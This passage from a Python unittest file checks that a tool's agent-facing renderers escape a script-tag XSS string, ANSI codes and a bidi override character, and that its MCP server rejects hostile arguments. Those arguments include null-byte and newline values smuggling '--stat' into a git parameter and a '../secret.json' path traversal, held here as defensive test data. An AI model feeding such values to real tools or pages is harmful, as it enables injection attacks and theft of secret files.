        with GitRepo({"src/a.py": "x = 1\n"}) as repo:
            c = parse_contract(
                {
                    "schema": 1,
                    "task": {"id": "esc-1", "title": "<b>title</b>\x1b[31m"},
                    "claims": [
                        {
                            "id": "C1",
                            "statement": "<script>alert(9)</script> | \x1b[31m\u202e",
                            "kind": "file_exists",
                            "path": "src/a.py",
                        }
                    ],
                }
            )
            ver = verify_contract(repo.root, c, repo.scan())
            a_text = render_agent_text(ver, color=False)
            self.assertNotIn("\x1b", a_text)
            self.assertNotIn("\u202e", a_text)
            a_md = render_agent_markdown(ver)
            self.assertNotIn("<script>", a_md)
            self.assertIn("&lt;script&gt;alert(9)&lt;/script&gt;", a_md)
            a_json = json.loads(render_agent_json(ver))
            self.assertEqual(a_json["result"]["verdict"], "verified")

    def test_mcp_rejects_oversized_or_control_char_arguments(self) -> None:
        with GitRepo() as repo:
            srv = McpServer(repo.root)
            srv.handle_message({"jsonrpc": "2.0", "id": 1, "method": "initialize"})
            for bad_args in (
                {"base": "main\x00--stat"},
                {"base": "main\n--stat"},
                {"base": "x" * 300},
                {"rule_id": "SP001\x00"},
                {"path": "../secret.json"},
            ):
                tool = (
                    "ctxproof_explain_rule"
                    if "rule_id" in bad_args
                    else ("ctxproof_evidence_status" if "path" in bad_args else "ctxproof_check")
                )
                resp = srv.handle_message(
                    {
                        "jsonrpc": "2.0",
                        "id": 2,
                        "method": "tools/call",
                        "params": {"name": tool, "arguments": bad_args},
                    }
                )
                if "path" in bad_args:
                    self.assertTrue(resp["result"]["isError"])
                else:
                    self.assertEqual(resp["error"]["code"], INVALID_PARAMS)


if __name__ == "__main__":
    unittest.main()
